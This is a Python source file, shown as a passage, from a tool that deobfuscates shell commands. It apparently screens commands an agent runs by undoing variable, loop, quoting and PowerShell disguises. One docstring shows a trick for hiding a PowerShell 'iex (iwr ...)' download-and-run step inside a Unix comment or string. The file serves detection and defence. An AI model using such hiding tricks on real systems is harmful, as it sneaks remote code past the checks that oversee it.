        if changed == text or len(changed) > MAX_TEXT:
            break
        text = changed
    return text


_LOOKS_UP = lazy(r"[(`]\s?\\?(?:which|whence|type|command|where\.exe|Get-Command|gcm|brew\s+--prefix|npm\s+(?:bin|prefix|config))\b", re.I)
_BOXES = lazy(r"\b(?:docker|podman|nerdctl|kubectl|oc)\s[^\n]{0,400}?\b(?:run|exec)\s")


AS_POWERSHELL = "as PowerShell reads it"
JOINED = "with its lines put together"
_A_LOOP, _DOES = lazy(r"\b(?:for|while)[ \t]", re.I), lazy(r"\bdo\b", re.I)
OTHER_VALUES = "with what else its variables may hold filled in"
_FILLED = frozenset(("with its variables filled in", OTHER_VALUES, "with its loops written out", "with its PowerShell variables filled in", "with the names it hides filled in", "with its cmd variables filled in",
                     "with its ^ and ` breaks removed", "without the programs that only start it", "read as one request", "what its pipe comes down to", "as seen from outside its container"))
FROM_A_FILE = "from a file"  # a line that no agent typed
# What unfold() says of a form when nothing was hidden: these stand before a finding's message
PLAINLY = lazy(r"(?:(?:as PowerShell reads it|run by [^\s:]{1,60}|with its (?:PowerShell |cmd )?variables filled in|with what else its variables may hold filled in|with its loops written out"
               r"|with the places of programs written out|with its \{a,b\} written out|with its `\.\.\.` written as \$\(\.\.\.\)|without the programs that only start it): ){1,8}")
_POWERSHELL = lazy(r"run by (?:(?:powershell|pwsh)(?:\.exe)?|iex|invoke-expression)$")
_CARET_ENDS = lazy(r"\^\r?\n")
_NOT_POWERSHELL = lazy(r"as PowerShell reads it|with its `\.\.\.` written|(?:run by|what the pipeline hands to) (?!(?:powershell|pwsh)(?:\.exe)?$|iex$|invoke-expression$)")


_IN_AN_INDEX = lazy(r"\w\[\s{0,9}(?=\$\((?!\()|`)")
_GIVEN_AS_IT_IS = lazy(r"='([^'\n]{0,4000}(?:\$\(|`)[^'\n]{0,4000})'")


def _run_as_values(text: str) -> list[str]:
    """X='a[$(...)]'; (( X )): bash runs what stands in an index when it works a sum out, and ${X@P} what a prompt may hold."""
    from .cmdread import _inner

    out: list[str] = []
    for m in islice(_IN_AN_INDEX.finditer(text), 20):
        found: list[tuple[str, str]] = []
        _inner(text[m.end():m.end() + 4000], found)
        out += [body for _, body in found[:1]]
    for m in islice(_GIVEN_AS_IT_IS.finditer(text), 20) if "@P}" in text else ():
        found = []
        _inner(m.group(1), found)
        out += [body for _, body in found]
    return out


def as_one(command: str, shell: str = "") -> str:
    """The command as its shell reads the lines: every one but PowerShell puts a line that ends in a backslash together with the next. One blank between its words.
    One that ends in a pipe, && or || goes on as well; without the name of the shell it is left as it is, because each finds the end of a text and of a remark in its own way."""
    if "\n" not in command and "  " not in command and "\t" not in command:
        return command
    from .goeson import for_powershell, goes_on, joined, open_end

    if shell != "powershell":
        return joined(command, True, bool(shell))
    command = joined(command, False)
    return for_powershell(command) if goes_on(command) or open_end(command) else command


def evened(command: str) -> str:
    """The command with one blank between its words, which is the same command in every shell. One whose lines go on is left alone: there they differ."""
    return command if "\\\n" in command or "\\\r\n" in command else as_one(command)


def is_run(how: str, payload: bool) -> bool:
    """Whether a form that unfold() gives is a command of its own, which may hold others: not the same command with a disguise taken off."""
    return payload or how.startswith(("run by ", AS_POWERSHELL, OTHER_VALUES))


def _said_anew(command: str, laid: list[str], stands: list[tuple[int, str]]) -> tuple[list[str], list[str]]:
    """The lines of a PowerShell reading that hold a command which the other readings do not see; and, as they are written, those that
    stand where a Unix shell sees a piece of a text or a remark: echo 'a'#'<newline>iex (iwr ...)<newline>#'"""
    from .cmdread import Command, Script, script_of

    def words(cmd: Command) -> tuple:
        return tuple((w.text.replace("\\", "/"), w.quoted and w.text[:1] in "~$*") for w in cmd.words)

    def pipes(script: Script) -> list[tuple]:
        """Each command with those that hand it something."""
        out, last, said = [], None, []
        for cmd, line, k in script.each:
            if line is not last:
                last, said = line, [words(c) for c in line]
            if cmd.words:
                out.append(tuple(said[max(0, k - 5):k + 1]))
        return out

    if not laid and not stands:
        return [], []
    script = script_of(command)
    known, seen = set(pipes(script)), {w.start for cmd, _, _ in script.top for w in cmd.words}

    def is_new(line: str) -> bool:
        return any(pipe not in known for pipe in pipes(Script(line)))

    hidden, upto = [], 0
    for at, line in stands:
        if at >= upto and at not in seen and len(hidden) < 40 and is_new(line):
            hidden.append(line)
            upto = at + len(line)
    return [line for line in laid if is_new(line)], hidden


@once
def laid_open(command: str, how: str = "") -> tuple[list[tuple[str, str, bool]], bool]:
    """What unfold() gives, and what each command in it hands on, down to the last one; and whether there is more than anybody looks at."""
    from .cmdread import DEEPEST
    from .effects import LIMIT

    out = list(unfold(command, how)[0])
    seen = {command, *(text for text, _, _ in out)}
    todo = [(text, was, 1) for text, was, payload in out if is_run(was, payload)]
    for line, was, level in todo:  # a line that is handed on may hand on another one
        if level > DEEPEST or len(out) >= LIMIT:
            return out, True
        for text, now, payload in unfold(line, was)[0]:
            if text not in seen:
                seen.add(text)
                out.append((text, now, payload))
                todo += [(text, now, level + 1)] * is_run(now, payload)
    return out, len(out) >= LIMIT


@once
def unfold(command: str, how: str = "", shell: str = "", typed: str = "") -> tuple[list[tuple[str, str, bool]], bool]:
    """(text, how, is_payload) for each command the given one stands for, and whether a pipeline into a shell could
    not be decoded. The command itself is not included. how: what unfold() said of the command, when it comes from there.
    shell: "bash" or "powershell" when nothing else can read it. typed: the command with the texts that a Unix shell only
    prints, when they were blanked in the one that is given: what is a text there may be a command for PowerShell."""
    if len(command) > MAX_TEXT:
        return [], False
    seen = {command}
    out: list[tuple[str, str, bool]] = []

    def add(text: str, how: str, payload: bool = False) -> None:
        text = evened(text.strip())
        if text and text not in seen and len(text) <= MAX_TEXT:
            seen.add(text)
            out.append((text, how, payload))

    given, reader = command, "powershell" if _POWERSHELL.match(how) else shell
    command = as_one(command, reader or "bash")  # PowerShell's own reading of it is made below
    add(command, JOINED)
    if _CMD_RUNS.search(command):  # cmd keeps the backslashes of a path, which the reading for a Unix shell below takes away
        for stmt in statements(command):
            if _CMD_RUNS.match(stmt) and (inner := _runner_inner(stmt)):
                add(inner, "run by cmd")
    base = plain_quotes(command)
    if base != command:
        add(base, "with its $'...' read")
    if BREAK_HINT.search(base) or IFS.search(base):
        base = unbreak(base)
        add(base, "with its quote, backslash and $IFS breaks removed")
    if "{" in base and "," in base:
        spread = with_braces(base)
        if spread != base:
            base = spread
            add(base, "with its {a,b} written out")
    if ("(" in base or "`" in base) and _LOOKS_UP.search(base):
        from .places import looked_up

        found_at = looked_up(base)
        if found_at != base:
            base = found_at
            add(base, "with the places of programs written out")
    from .varflow import filled_in

    if in_turn := filled_in(base) if how not in _FILLED else []:  # x="$x a" would grow each time
        base, *others = in_turn
        add(base, "with its variables filled in")
        for text in others:
            add(text, OTHER_VALUES)
        if BREAK_HINT.search(base) or IFS.search(base):
            base = unbreak(base)
            add(base, "with its quote, backslash and $IFS breaks removed")
    if len(base) < 100_000 and _A_LOOP.search(base) and _DOES.search(base):
        from .loops import written_out

        looped = written_out(base)
        if looped != base:
            base = looped
            add(base, "with its loops written out")
    if "$" in base and _PS_SETS.search(base):
        filled = _ps_filled(base)
        if filled != base:
            base = filled
            add(base, "with its PowerShell variables filled in")
    filled = named(base)
    if filled != base:
        base = filled
        add(base, "with the names it hides filled in")
    if CMD_SET.search(base):
        base, *others = cmd_variables(base) if how not in _FILLED else [base]
        add(base, "with its cmd variables filled in")
        for text in others:
            add(text, OTHER_VALUES)
    if _CARET.search(base) or _BACKTICK.search(base):
        base = _BACKTICK.sub("", _CARET.sub("", base))
        add(base, "with its ^ and ` breaks removed")
    whole = base  # before brackets are taken off
    plain = unwrap(base)
    if plain != base:
        base = plain
        add(base, "without the programs that only start it")
    from .cmdread import downloads_run, handed_lines, out_of_containers, plain_requests, script_of

    if _BOXES.search(whole):
        add(out_of_containers(whole), "as seen from outside its container")
    taken = script_of(whole)
    for text in plain_requests(taken) if "://" in whole else ():
        add(text, "read as one request")
    direct = [m.group(1) for m in _DIRECT_PIPE.finditer(base)]
    for text in piped_downloads(base) + downloads_run(taken) + fed_otherwise(whole):
        if text.rsplit("| ", 1)[-1].split()[0] not in direct:  # there the rules see it as it is written
            add(text, "what its pipe comes down to")
    for stmt in statements(base):
        inner = _runner_inner(stmt)
        if inner:
            add(inner, f"run by {stmt.split()[0].rsplit('/', 1)[-1]}")
    found, undecoded = payloads(base)
    for body, found_as in found:
        add(body, found_as, payload=True)
    for body in _run_as_values(command) if "[" in command or "@P}" in command else ():
        add(body, "run by bash")
    bracketed = ticks_as_brackets(command) if command.count("`") > 1 and shell != "powershell" and not _POWERSHELL.match(how) else command  # `" is a quote there
    add(bracketed, "with its `...` written as $(...)")
    for text in filled_in(bracketed) if bracketed != command and how not in _FILLED else ():
        add(text, OTHER_VALUES)
    if shell != "bash" and not _NOT_POWERSHELL.match(how):
        from .psread import as_shell, may_be  # only where somebody may be using it: a hook is a new process before every step

        typed = as_one(typed or given, reader)
        if how and how != FROM_A_FILE or may_be(typed, sure=how == FROM_A_FILE):
            typed = typed.replace("\r\n", "\n").replace("\r", "\n")
            stands: list[tuple[int, str]] = []
            laid = as_shell(typed, shell == "powershell" or bool(_POWERSHELL.match(how)), stands)
            anew, hidden = _said_anew(typed, [line for line in laid if line[:7] != "export "], stands)  # PowerShell knows no export
            for text in ("\n".join(anew), *hidden):
                add(text, AS_POWERSHELL)
    if shell != "bash" and _CARET_ENDS.search(command):
        add(_CARET_ENDS.sub("", command), "run by cmd")
    for script in [taken, *(script_of(text) for text in dict.fromkeys((command, bracketed)) if text != whole)]:  # cmd keeps the backslashes that a Unix shell takes away
        for text, prog in handed_lines(script):
            add(text, f"run by {prog}")
    return out, undecoded
